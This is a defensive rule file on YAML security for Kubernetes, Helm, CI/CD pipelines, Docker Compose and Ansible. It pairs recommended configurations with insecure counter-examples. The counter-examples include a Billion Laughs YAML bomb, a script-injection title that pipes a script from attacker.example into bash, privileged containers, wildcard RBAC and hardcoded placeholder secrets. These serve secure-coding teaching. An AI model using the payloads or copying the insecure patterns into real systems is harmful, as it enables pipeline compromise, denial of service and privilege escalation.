# YAML-Specific Security Rules

Aligned with: IEC 62443-4-1 · IEC 62443-4-2 · OWASP Top 10 · CWE Top 25

---

> This file is loaded by `security.md` when YAML files are in scope:
> Kubernetes manifests, Helm charts, Docker Compose, CI/CD pipelines (GitHub Actions, GitLab CI, Azure Pipelines), Ansible playbooks, or any application config.
> Global security rules always apply — see `security.md`.
> Last reviewed: 2026-12-23 (Sections 10, 14 and 15 only); 2026-12-25 (manifest scan in Section 9)

---

## 1. GENERAL RULES

- **NEVER** store secrets, credentials, tokens, or private keys in YAML files committed to version control.
- **ALWAYS** treat YAML files as code — apply the same review, linting, and scanning standards.
- **NEVER** parse YAML from untrusted sources without resource limits — YAML bomb / anchor expansion risk.
- Use **`yamllint`** and security-specific scanners (**Checkov**, **Trivy**, **Kubesec**, **kube-score**) in CI/CD.
- **ALWAYS** pin image tags and dependency versions exactly — never use `latest` or open ranges.
- **NEVER** disable security controls via YAML flags for convenience (e.g., `privileged: true`, `hostPID: true`).

---

## 2. SECRETS & CREDENTIALS (CWE-312 / CWE-798)

- **NEVER** hardcode passwords, API keys, tokens, certificates, or connection strings in any YAML file.
- **NEVER** store secrets in `values.yaml`, `docker-compose.yml`, or CI/CD pipeline YAML — even in private repos.
- Use **Azure Key Vault**, **HashiCorp Vault**, **AWS Secrets Manager**, or **External Secrets Operator** for secret injection at runtime.
- Reference secrets by name only — never by value — in Kubernetes manifests.
- Enable **encryption at rest** for Kubernetes `etcd` — Kubernetes Secrets are base64-encoded, not encrypted, by default.
- **NEVER** log environment variables that may contain secrets.

```yaml
# ✅ DO — reference a Kubernetes Secret by name
apiVersion: apps/v1
kind: Deployment
metadata:
  name: my-app
spec:
  template:
    spec:
      containers:
        - name: my-app
          image: example/my-app:1.2.3
          env:
            - name: DB_PASSWORD
              valueFrom:
                secretKeyRef:
                  name: my-app-db-secret  # secret managed externally
                  key: password

# ✅ DO — External Secrets Operator (pulls from Azure Key Vault at runtime)
apiVersion: external-secrets.io/v1
kind: ExternalSecret
metadata:
  name: my-app-db-secret
spec:
  refreshInterval: 1h
  secretStoreRef:
    name: azure-keyvault-store
    kind: ClusterSecretStore
  target:
    name: my-app-db-secret
  data:
    - secretKey: password
      remoteRef:
        key: my-app-db-password

# ❌ DON'T — hardcoded secret in manifest
env:
  - name: DB_PASSWORD
    value: "SuperSecret123!"

# ❌ DON'T — secret in values.yaml
database:
  password: "SuperSecret123!"
```

---

## 3. YAML BOMB / ANCHOR EXPANSION (DoS)

- **NEVER** allow YAML with deeply nested anchors and aliases from untrusted sources.
- **ALWAYS** use YAML parsers with configurable resource limits (max depth, max alias count) when parsing user-supplied YAML.
- **NEVER** use YAML anchors in security-sensitive configuration files where untrusted input is possible.
- Validate and sanitize YAML from external sources before parsing.

```yaml
# ❌ DON'T — YAML bomb (Billion Laughs — DoS via anchor expansion)
a: &a ["lol","lol","lol","lol","lol","lol","lol","lol","lol"]
b: &b [*a,*a,*a,*a,*a,*a,*a,*a,*a]
c: &c [*b,*b,*b,*b,*b,*b,*b,*b,*b]
d: &d [*c,*c,*c,*c,*c,*c,*c,*c,*c]
# → expands to billions of strings on parse

# ✅ DO — use anchors only for legitimate config deduplication in trusted files
defaults: &defaults
  restartPolicy: Always
  imagePullPolicy: IfNotPresent

production:
  <<: *defaults
  replicas: 3
```

---

## 4. KUBERNETES — POD SECURITY CONTEXT (CWE-250 / CWE-269)

- **ALWAYS** set `runAsNonRoot: true` — never run containers as root.
- **ALWAYS** set `allowPrivilegeEscalation: false` on every container.
- **ALWAYS** set `readOnlyRootFilesystem: true` — mount `emptyDir` volumes for writable paths.
- **ALWAYS** drop all Linux capabilities and add back only what is explicitly required.
- **NEVER** set `privileged: true` — grants full host kernel access.
- **NEVER** set `hostPID: true`, `hostIPC: true`, or `hostNetwork: true` unless operationally justified and reviewed.
- **ALWAYS** define a specific `runAsUser` and `runAsGroup` with non-zero IDs.
- **ALWAYS** check the cluster itself against a recorded baseline as well (e.g., the CIS Kubernetes
  Benchmark with kube-bench) — `system-hardening-security.md`.

```yaml
# ✅ DO — hardened securityContext
apiVersion: apps/v1
kind: Deployment
metadata:
  name: my-app
spec:
  template:
    spec:
      securityContext:
        runAsNonRoot: true
        runAsUser: 10001
        runAsGroup: 10001
        fsGroup: 10001
        seccompProfile:
          type: RuntimeDefault
      containers:
        - name: my-app
          image: example/my-app:1.2.3
          securityContext:
            allowPrivilegeEscalation: false
            readOnlyRootFilesystem: true
            privileged: false
            capabilities:
              drop:
                - ALL
              add: []          # add only if explicitly required, e.g. NET_BIND_SERVICE
          volumeMounts:
            - name: tmp
              mountPath: /tmp  # writable volume for temp files
      volumes:
        - name: tmp
          emptyDir: {}

# ❌ DON'T
securityContext:
  privileged: true
  runAsUser: 0
  allowPrivilegeEscalation: true
  readOnlyRootFilesystem: false
```

---

## 5. KUBERNETES — RBAC (CWE-285 / CWE-732)

- **ALWAYS** follow the principle of least privilege — grant only the minimum permissions required.
- **NEVER** use `cluster-admin` for application service accounts.
- **NEVER** use wildcard (`*`) verbs or resources in `Role` / `ClusterRole` definitions.
- **ALWAYS** use `Role` + `RoleBinding` (namespace-scoped) over `ClusterRole` + `ClusterRoleBinding` where possible.
- **NEVER** use the `default` ServiceAccount for applications — create dedicated ServiceAccounts.
- Set `automountServiceAccountToken: false` unless the pod explicitly needs API access.
- **NEVER** add users or service accounts to the `system:masters` group.

```yaml
# ✅ DO — least-privilege Role
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: my-app-role
  namespace: production
rules:
  - apiGroups: [""]
    resources: ["configmaps"]
    verbs: ["get", "list"]     # read-only, specific resource only

---
# ✅ DO — dedicated ServiceAccount with token disabled
apiVersion: v1
kind: ServiceAccount
metadata:
  name: my-app-sa
  namespace: production
automountServiceAccountToken: false

# ❌ DON'T — wildcard permissions
rules:
  - apiGroups: ["*"]
    resources: ["*"]
    verbs: ["*"]

# ❌ DON'T — cluster-admin for app service account
roleRef:
  kind: ClusterRole
  name: cluster-admin
```

---

## 6. KUBERNETES — NETWORK POLICY

- **ALWAYS** implement a default deny-all ingress and egress policy per namespace.
- **ALWAYS** use allowlist rules — explicitly permit only required traffic.
- **NEVER** leave pods without a NetworkPolicy — unprotected pods accept all traffic.
- Restrict inter-namespace communication to prevent lateral movement.
- Define explicit egress rules — prevent unauthorized data exfiltration.

```yaml
# ✅ DO — default deny-all policy (apply first in every namespace)
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: default-deny-all
  namespace: production
spec:
  podSelector: {}        # applies to all pods in namespace
  policyTypes:
    - Ingress
    - Egress

---
# ✅ DO — explicit allowlist for my-app
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: my-app-network-policy
  namespace: production
spec:
  podSelector:
    matchLabels:
      app: my-app
  policyTypes:
    - Ingress
    - Egress
  ingress:
    - from:
        - podSelector:
            matchLabels:
              app: api-gateway
      ports:
        - protocol: TCP
          port: 8080
  egress:
    - to:
        - podSelector:
            matchLabels:
              app: postgres
      ports:
        - protocol: TCP
          port: 5432

# ❌ DON'T — no NetworkPolicy (all traffic allowed by default)
# ❌ DON'T — allow all ingress/egress explicitly
spec:
  podSelector: {}
  ingress:
    - {}   # allows all ingress — defeats the purpose
```

---

## 7. KUBERNETES — RESOURCE LIMITS (DoS PREVENTION)

- **ALWAYS** define `resources.requests` and `resources.limits` for every container.
- **NEVER** deploy containers without resource limits — enables DoS via resource exhaustion.
- Set `LimitRange` objects per namespace to enforce defaults.
- Use `ResourceQuota` per namespace to cap total cluster resource consumption.

```yaml
# ✅ DO — resource limits on every container
containers:
  - name: my-app
    image: example/my-app:1.2.3
    resources:
      requests:
        cpu: "100m"
        memory: "128Mi"
      limits:
        cpu: "500m"
        memory: "256Mi"

# ✅ DO — LimitRange for namespace defaults
apiVersion: v1
kind: LimitRange
metadata:
  name: default-limits
  namespace: production
spec:
  limits:
    - type: Container
      default:
        cpu: "500m"
        memory: "256Mi"
      defaultRequest:
        cpu: "100m"
        memory: "128Mi"
      max:
        cpu: "2"
        memory: "1Gi"

# ❌ DON'T — no resource limits
containers:
  - name: my-app
    image: example/my-app:latest  # also: never use latest
```

---

## 8. KUBERNETES — IMAGE SECURITY

- **NEVER** use `latest` or mutable image tags — always pin to an exact digest or immutable version tag.
- **ALWAYS** use images from trusted, internal registries — never pull from public Docker Hub in production.
- Set `imagePullPolicy: Always` when using digest-pinned images.
- Enable **image signing and verification** (Cosign / Notary) enforced via Kyverno or OPA Gatekeeper.
- Scan all images for CVEs with **Trivy** or **Grype** in CI before deployment.

```yaml
# ✅ DO — pinned digest for immutability
image: example.azurecr.io/my-app@sha256:abc123def456...
imagePullPolicy: Always

# ✅ DO — pinned semantic version tag (minimum acceptable)
image: example.azurecr.io/my-app:1.2.3
imagePullPolicy: IfNotPresent

# ❌ DON'T
image: my-app:latest
image: node:lts
image: ubuntu
```

---

## 9. HELM CHART SECURITY

- **NEVER** put secrets or credentials in `values.yaml` — even as placeholders with comments.
- **ALWAYS** provide a `values.schema.json` to validate Helm values at deploy time.
- **NEVER** use `{{ .Values.someField | quote }}` with unvalidated user-controlled values — template injection risk.
- Use `helm lint` in CI and scan the rendered manifests: `helm template <chart> > rendered.yaml`, then
  `checkov -f rendered.yaml --framework kubernetes`. Checkov does not read from a pipe —
  `helm template | checkov` scans nothing and passes (tested).
- Verify chart dependencies come from trusted, pinned repositories.
- Use **Helm Secrets** plugin or **External Secrets Operator** for secret injection.

```yaml
# ✅ DO — values.yaml with no secrets, only references
database:
  secretName: my-app-db-secret   # name of the K8s Secret — no value

image:
  repository: example.azurecr.io/my-app
  tag: "1.2.3"                   # pinned version

# ✅ DO — Helm template using secret reference
env:
  - name: DB_PASSWORD
    valueFrom:
      secretKeyRef:
        name: {{ .Values.database.secretName | quote }}   # quote: a crafted value cannot inject YAML
        key: password

# ❌ DON'T — secret value in values.yaml
database:
  password: "SuperSecret123!"

# ❌ DON'T — unpinned chart dependency
dependencies:
  - name: postgresql
    version: ">=12.0.0"     # use exact version: "12.5.6"
    repository: https://charts.example.com/stable
```

---

## 10. CI/CD PIPELINE YAML (GitHub Actions / GitLab CI / Azure Pipelines)

- **NEVER** hardcode secrets in pipeline YAML — use the platform's secret store (GitHub Secrets, Azure Key Vault, GitLab CI Variables).
- **NEVER** print secrets to pipeline logs. Stored secrets are masked automatically, but not reliably once
  transformed (Base64, URL-encoded) or kept as structured data (JSON) — store each sensitive value as its own secret.
- **ALWAYS** register sensitive values that are not stored secrets (tokens fetched or derived at run time) with
  `::add-mask::` (GitHub Actions) or the platform's equivalent before they are used — pass the value through a
  shell variable.
- **ALWAYS** pass secrets to scripts through `env:`, never as `${{ secrets.* }}` inside `run:` — the expression is
  pasted into the generated script — and never as command-line arguments, which other processes on the runner can read.
- **ALWAYS** pin GitHub Actions to a full commit SHA — never to a mutable tag (`@v3`, `@main`).
- **NEVER** use `pull_request_target` with `actions/checkout` on untrusted forks without explicit protection.
- **NEVER** put `${{ }}` expressions with untrusted values directly into `run:` — titles and bodies of issues and
  pull requests, comments, branch names, commit messages, `workflow_dispatch` inputs, outputs of earlier steps.
  The expression is pasted into the script before the shell starts, so a crafted title becomes code (script
  injection). Pass the value through `env:` and quote the variable in the script.
- **ALWAYS** set `permissions: {}` at workflow level and grant each job only the scopes it needs — scopes not
  listed in a `permissions:` block are `none`. Set the repository's default token permission to read-only.
- **ALWAYS** set `persist-credentials: false` on `actions/checkout` unless a later step pushes with Git —
  otherwise the token stays readable for every later step and action in the job.
- **NEVER** restore a dependency cache in a job that publishes releases or holds publishing credentials. Caches
  are not signed or verified, and a less trusted workflow on the default branch can write the cache a release
  job restores (cache poisoning). Setup actions may cache by default — turn it off explicitly
  (`package-manager-cache: false` for `actions/setup-node`, `cache: false` for `actions/setup-go`) and install
  from the lock file.
- **NEVER** fetch tools at run time with an open or missing version (`npx pkg@^1`, `pipx run pkg`, `uvx pkg`)
  in a job that holds secrets or write permissions — pin the exact version or install from the lock file.
- **ALWAYS** run jobs that deploy or publish in an environment (`environment: production`) and store their
  secrets as environment secrets — they are available only to jobs that reference the environment, and only
  after approval where a required reviewer is configured. Restrict the environment to the default or protected
  branches, require a reviewer and prevent self-review where the plan offers it; otherwise document the gap
  (`infrastructure-security.md` Section 11).
- **NEVER** run CI pipelines with `privileged: true` containers unless strictly necessary.
- Validate all inputs in reusable workflows — treat them as untrusted.
- **ALWAYS** check workflow files with a maintained static analyser for CI configuration (e.g., zizmor) on every
  pull request — it reports the patterns above.

```yaml
# ✅ DO — GitHub Actions: pinned SHA, environment secrets via env, run-time token masked, minimal permissions
name: Build and Deploy

on:
  push:
    branches: [main]

permissions: {}         # nothing by default — each job lists what it needs

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production   # secrets below are environment secrets: only this job gets them, after approval
    permissions:
      contents: read    # the registry login below uses its own credentials, not the GitHub token
    steps:
      - name: Checkout
        uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1  # v7.0.1 — pinned SHA
        with:
          persist-credentials: false   # no later step pushes with Git

      - name: Log in to registry
        uses: docker/login-action@81c6f93d4bc991e510b342a00b419b3bb4efc5c6  # v4.7.0 — pinned SHA
        with:
          registry: example.azurecr.io
          username: ${{ secrets.ACR_USERNAME }}   # environment secret of "production"
          password: ${{ secrets.ACR_PASSWORD }}

      - name: Request a short-lived deploy token
        env:
          API_KEY: ${{ secrets.DEPLOY_API_KEY }}   # stored secret: masked automatically, enters as a variable
        run: |
          # printf is a shell builtin: the key reaches curl on stdin, not on its command line
          token="$(printf 'header = "Authorization: Bearer %s"\n' "$API_KEY" \
            | curl --fail --silent --show-error --config - https://auth.example.com/token)"
          echo "::add-mask::$token"                 # generated at run time: register before any use
          DEPLOY_TOKEN="$token" ./deploy.sh

# ❌ DON'T — mutable action tag, hardcoded secret
steps:
  - uses: actions/checkout@v3          # mutable — can be tampered
  - run: docker login -u admin -p SuperSecret123!  # hardcoded

# ❌ DON'T — secret expression inside the script, secret on the command line
steps:
  - run: echo "::add-mask::${{ secrets.ACR_PASSWORD }}"        # stored secrets are masked already
  - run: ./deploy.sh --password "${{ secrets.ACR_PASSWORD }}"   # pasted into the script, visible in `ps`

# ❌ DON'T — overly broad permissions
permissions: write-all
```

```yaml
# ✅ DO — untrusted values reach the script as data, not as code
on:
  pull_request:

permissions: {}         # this job needs no token at all

jobs:
  check-title:
    runs-on: ubuntu-latest
    steps:
      - name: Check pull request title
        env:
          TITLE: ${{ github.event.pull_request.title }}
        run: |
          pattern='^(feat|fix|docs|chore)(\([a-z0-9-]+\))?: .+'
          if [[ ! "$TITLE" =~ $pattern ]]; then
            echo "::error::Pull request title must follow Conventional Commits"
            exit 1
          fi

# ❌ DON'T — the title is pasted into the script before bash starts
      - run: echo "Checking ${{ github.event.pull_request.title }}"
# A title such as  x"; curl -fsS https://attacker.example/x.sh | bash; echo "  runs the attacker's script.

# ❌ DON'T — release job restores a cache and fetches a tool with an open version range
  release:
    permissions:
      contents: write
      id-token: write
    steps:
      - uses: actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1  # v7.1.0
        with:
          cache: npm                  # restored from the default branch scope, not verified
      - run: npx semantic-release@^25  # resolved at run time, runs with the release permissions
```

```yaml
# ✅ DO — GitLab CI: secret from CI variable, not hardcoded
deploy:
  stage: deploy
  script:
    - docker login -u "$CI_REGISTRY_USER" -p "$CI_REGISTRY_PASSWORD" "$CI_REGISTRY"
    - kubectl apply -f k8s/
  environment:
    name: production

# ❌ DON'T
deploy:
  script:
    - docker login -u admin -p SuperSecret123! registry.example.com
```

---

## 11. DOCKER COMPOSE SECURITY

- **NEVER** use `privileged: true` in Docker Compose services.
- **NEVER** hardcode secrets in `docker-compose.yml` — use Docker Secrets or `.env` files (excluded from VCS).
- **ALWAYS** define resource limits (`mem_limit`, `cpus`).
- **NEVER** expose unnecessary ports to `0.0.0.0` — bind to `127.0.0.1` for local-only services.
- Set `read_only: true` on container filesystems where possible.
- **NEVER** use `network_mode: host` in production.

```yaml
# ✅ DO — hardened Docker Compose service
services:
  my-app:
    image: example.azurecr.io/my-app:1.2.3
    read_only: true
    user: "10001:10001"
    ports:
      - "127.0.0.1:8080:8080"    # localhost only — not 0.0.0.0
    environment:
      - DB_PASSWORD_FILE=/run/secrets/db_password   # Docker Secret
    secrets:
      - db_password
    mem_limit: 256m
    cpus: "0.5"
    security_opt:
      - no-new-privileges:true
    tmpfs:
      - /tmp                     # writable temp in memory

secrets:
  db_password:
    external: true               # managed externally

# ❌ DON'T
services:
  my-app:
    image: my-app:latest
    privileged: true
    network_mode: host
    ports:
      - "8080:8080"              # binds to 0.0.0.0
    environment:
      - DB_PASSWORD=SuperSecret123!
```

---

## 12. ANSIBLE PLAYBOOK SECURITY

- **NEVER** hardcode secrets in Ansible playbooks or `vars` files committed to VCS.
- **ALWAYS** use **Ansible Vault** to encrypt sensitive variable files.
- **NEVER** use `no_log: false` on tasks that handle secrets — set `no_log: true`.
- **NEVER** use `shell` or `command` modules with unvalidated user-supplied variables — command injection risk.
- Use `become: true` only when strictly necessary — apply least privilege.

```yaml
# ✅ DO — Ansible: Vault-encrypted variable, no_log
- name: Deploy application
  hosts: production
  vars_files:
    - vars/secrets.yml        # encrypted with ansible-vault
  tasks:
    - name: Set database password
      ansible.builtin.lineinfile:
        path: /etc/myapp/config.ini
        line: "DB_PASSWORD={{ db_password }}"
      no_log: true            # prevents secret from appearing in logs

# ✅ DO — parameterized command (no shell interpolation)
- name: Run migration
  ansible.builtin.command:
    argv: ["python", "manage.py", "migrate", "--database={{ db_name }}"]  # argv = list, no shell; cmd expects a string

# ❌ DON'T — hardcoded secret
- name: Deploy application
  hosts: production
  vars:
    db_password: "SuperSecret123!"

# ❌ DON'T — shell module with variable interpolation
- name: Run script
  ansible.builtin.shell: "python manage.py migrate --db={{ user_input }}"
```

---

## 13. POLICY ENFORCEMENT — OPA / KYVERNO

- **ALWAYS** enforce Pod Security Standards via **Kyverno** or **OPA Gatekeeper** as admission controllers.
- Block privileged containers, `hostPID`, `hostNetwork`, `hostIPC` cluster-wide via policy.
- Require resource limits on all containers via policy.
- Require image signatures (Cosign) before admission.
- Enforce label schemas for traceability and incident response.

```yaml
# ✅ DO — Kyverno policy: block privileged containers
apiVersion: kyverno.io/v1
kind: ClusterPolicy
metadata:
  name: disallow-privileged-containers
spec:
  validationFailureAction: Enforce
  rules:
    - name: check-privileged
      match:
        any:
          - resources:
              kinds: [Pod]
      validate:
        message: "Privileged containers are not allowed."
        pattern:
          spec:
            containers:
              - =(securityContext):
                  =(privileged): false

# ✅ DO — Kyverno policy: require resource limits
apiVersion: kyverno.io/v1
kind: ClusterPolicy
metadata:
  name: require-resource-limits
spec:
  validationFailureAction: Enforce
  rules:
    - name: check-limits
      match:
        any:
          - resources:
              kinds: [Pod]
      validate:
        message: "Resource limits must be defined for all containers."
        pattern:
          spec:
            containers:
              - resources:
                  limits:
                    cpu: "?*"
                    memory: "?*"
```

---

## 14. AI-ASSISTED CODE — YAML SPECIFIC

- AI frequently suggests `privileged: true` — **always** replace with `privileged: false` and drop all capabilities.
- AI may suggest `image: latest` — **always** pin to an exact version or digest.
- AI may suggest hardcoded secrets in `env:` blocks — **always** replace with `secretKeyRef`.
- AI may suggest wildcard RBAC permissions (`verbs: ["*"]`) — **always** restrict to specific verbs.
- AI may suggest no `resources.limits` — **always** add explicit CPU and memory limits.
- AI may suggest GitHub Actions with mutable `@v3` tags — **always** pin to full commit SHA.
- AI often writes `${{ github.event.* }}` or `${{ secrets.* }}` directly into `run:` — **always** move the value
  into `env:` and quote the variable.
- AI may omit `NetworkPolicy` — **always** add default deny-all + explicit allowlist.
- Record AI assistance in version control, not in code comments: a `Co-Authored-By:` trailer naming
  the AI tool on commits with AI-generated changes, never stripped or blocked (`security.md` Section 4).

---

## 15. ABSOLUTE DON'TS — YAML

| ❌ Never Use | Reason |
| --- | --- |
| Hardcoded secrets / passwords in any YAML file | Credential exposure (CWE-798) |
| `privileged: true` in pod/container spec | Full host kernel access (CWE-250) |
| `runAsUser: 0` / `runAsNonRoot: false` | Container runs as root (CWE-269) |
| `allowPrivilegeEscalation: true` | Privilege escalation (CWE-269) |
| `readOnlyRootFilesystem: false` (default) | Filesystem tampering |
| `capabilities.add: [ALL]` | Full Linux capabilities |
| `hostPID: true` / `hostIPC: true` / `hostNetwork: true` | Host namespace exposure |
| `image: latest` or mutable tags | Unpredictable, unverifiable deployments |
| Images from untrusted public registries | Supply chain attack |
| RBAC wildcard `verbs: ["*"]` / `resources: ["*"]` | Over-privileged access (CWE-732) |
| `cluster-admin` for application service accounts | Unrestricted cluster access |
| `automountServiceAccountToken: true` (default) | Unnecessary API access |
| No `NetworkPolicy` (default allow-all) | Lateral movement risk |
| No `resources.limits` on containers | DoS via resource exhaustion |
| YAML anchors with untrusted input | YAML bomb / DoS |
| Secrets in `values.yaml` | Credential exposure (CWE-798) |
| Mutable GitHub Actions tags (`@v3`, `@main`) | Supply chain attack |
| `pull_request_target` with untrusted fork checkout | Pipeline injection |
| `${{ }}` with untrusted values or secrets inside `run:` | Script injection, secret pasted into the script |
| Missing `permissions:` or `permissions: write-all` | Token with more rights than the job needs |
| `actions/checkout` without `persist-credentials: false` when nothing pushes | Token readable by every later step |
| Dependency cache in a release or publishing job | Cache poisoning |
| `npx pkg@^1`, `pipx run pkg` in jobs with secrets | Unreviewed code runs with the job's permissions |
| `no_log: false` on Ansible secret tasks | Secret leakage in logs |
| `shell` module with unvalidated variables in Ansible | Command Injection (CWE-78) |
| No policy enforcement (OPA / Kyverno) | Misconfiguration goes undetected |

---

*Maintained by: H2FSpawn*
*Aligned with: IEC 62443-4-1 · IEC 62443-4-2 · OWASP Top 10 · CWE Top 25*
